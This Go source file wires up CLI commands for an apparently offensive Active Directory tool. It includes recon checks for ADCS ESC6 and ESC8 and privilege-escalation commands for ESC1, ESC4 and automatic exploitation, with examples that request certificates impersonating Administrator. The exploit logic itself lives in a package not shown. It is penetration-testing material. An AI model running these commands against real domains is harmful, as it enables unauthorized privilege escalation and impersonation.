package main

import (
	"os"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/adcs"
)

var esc6CheckCmd = &cobra.Command{
	Use:   "esc6-check",
	Short: "Check for ESC6 (EDITF_ATTRIBUTESUBJECTALTNAME2 misconfiguration)",
	Long: `Check if Certificate Authorities have the EDITF_ATTRIBUTESUBJECTALTNAME2 flag enabled.

When set, the CA accepts a Subject Alternative Name on any template, regardless of
whether the template has ENROLLEE_SUPPLIES_SUBJECT — typically a critical
misconfiguration in legacy CA deployments.`,
	Example: `  stingad esc6-check
  stingad -v esc6-check`,
	Run: func(cmd *cobra.Command, args []string) {
		if err := adcs.CheckESC6(); err != nil {
			output.PrintError("ESC6 check failed: %v", err)
			os.Exit(1)
		}
	},
}

var adcsESC1Cmd = &cobra.Command{
	Use:   "adcs-esc1",
	Short: "Exploit ADCS ESC1 (Subject Alternative Name in client-auth template)",
	Long: `Request a certificate from a template that allows client authentication
and lets the enrollee specify the Subject Alternative Name (SAN).`,
	Example: `  stingad adcs-esc1 --template VulnTemplate --target Administrator --ca CA01.corp.local
  stingad adcs-esc1 --template User --target DA --ca CA01 --outfile admin.pem`,
	Run: func(cmd *cobra.Command, args []string) {
		templateName, _ := cmd.Flags().GetString("template")
		targetUser, _ := cmd.Flags().GetString("target")
		caServer, _ := cmd.Flags().GetString("ca")
		outfile, _ := cmd.Flags().GetString("outfile")

		if templateName == "" || targetUser == "" || caServer == "" {
			output.PrintError("Usage: stingad adcs-esc1 --template NAME --target USER --ca SERVER")
			os.Exit(1)
		}

		if err := adcs.ESC1(templateName, targetUser, caServer, outfile); err != nil {
			output.PrintError("ADCS ESC1 failed: %v", err)
			os.Exit(1)
		}
	},
}

var adcsESC4Cmd = &cobra.Command{
	Use:   "adcs-esc4",
	Short: "Exploit ADCS ESC4 (template ACL abuse)",
	Long: `Use GenericWrite/WriteDacl on a template to make it ESC1-vulnerable, exploit
it, then restore the original configuration.`,
	Example: `  stingad adcs-esc4 --template WebServer --target Administrator`,
	Run: func(cmd *cobra.Command, args []string) {
		templateName, _ := cmd.Flags().GetString("template")
		targetUser, _ := cmd.Flags().GetString("target")
		if templateName == "" || targetUser == "" {
			output.PrintError("Usage: stingad adcs-esc4 --template NAME --target USER")
			os.Exit(1)
		}
		if err := adcs.ESC4(templateName, targetUser); err != nil {
			output.PrintError("ADCS ESC4 failed: %v", err)
			os.Exit(1)
		}
	},
}

var adcsAutoCmd = &cobra.Command{
	Use:   "adcs-auto",
	Short: "Automatically discover and exploit vulnerable ADCS templates",
	Long: `Enumerate all certificate templates, identify ESC1 candidates, and attempt
to use them to impersonate the target user. Combines template enumeration with ESC1.`,
	Example: `  stingad adcs-auto --target Administrator --ca CA01.corp.local
  stingad adcs-auto --target DA --ca CA01 --outdir ./certs`,
	Run: func(cmd *cobra.Command, args []string) {
		targetUser, _ := cmd.Flags().GetString("target")
		caServer, _ := cmd.Flags().GetString("ca")
		outdir, _ := cmd.Flags().GetString("outdir")
		if targetUser == "" || caServer == "" {
			output.PrintError("Usage: stingad adcs-auto --target USER --ca SERVER")
			os.Exit(1)
		}
		if err := adcs.AutoExploitADCS(targetUser, caServer, outdir); err != nil {
			output.PrintError("ADCS auto-exploitation failed: %v", err)
			os.Exit(1)
		}
	},
}

var esc8CheckCmd = &cobra.Command{
	Use:   "esc8-check",
	Short: "Check for ESC8 (ADCS Web Enrollment endpoints)",
	Long: `Detect Certificate Authorities with web enrollment enabled. HTTP web
enrollment is susceptible to NTLM relay.`,
	Example: `  stingad esc8-check
  stingad -v esc8-check`,
	Run: func(cmd *cobra.Command, args []string) {
		if _, err := adcs.CheckESC8WebEnrollment(); err != nil {
			output.PrintError("ESC8 check failed: %v", err)
			os.Exit(1)
		}
	},
}

func init() {
	adcsESC1Cmd.Flags().String("template", "", "Certificate template name")
	adcsESC1Cmd.Flags().String("target", "", "Target user to impersonate")
	adcsESC1Cmd.Flags().String("ca", "", "CA server hostname")
	adcsESC1Cmd.Flags().String("outfile", "", "Output file for certificate (optional)")

	adcsESC4Cmd.Flags().String("template", "", "Certificate template name")
	adcsESC4Cmd.Flags().String("target", "", "Target user to impersonate")

	adcsAutoCmd.Flags().String("target", "", "Target user to impersonate")
	adcsAutoCmd.Flags().String("ca", "", "CA server hostname")
	adcsAutoCmd.Flags().String("outdir", "", "Output directory for certificates (optional)")

	// ESC*-check commands are recon; ESC*-exploit commands are privesc.
	rootCmd.AddCommand(assignGroup(groupRecon, esc6CheckCmd, esc8CheckCmd)...)
	rootCmd.AddCommand(assignGroup(groupPrivesc,
		adcsESC1Cmd,
		adcsESC4Cmd,
		adcsAutoCmd,
	)...)
}
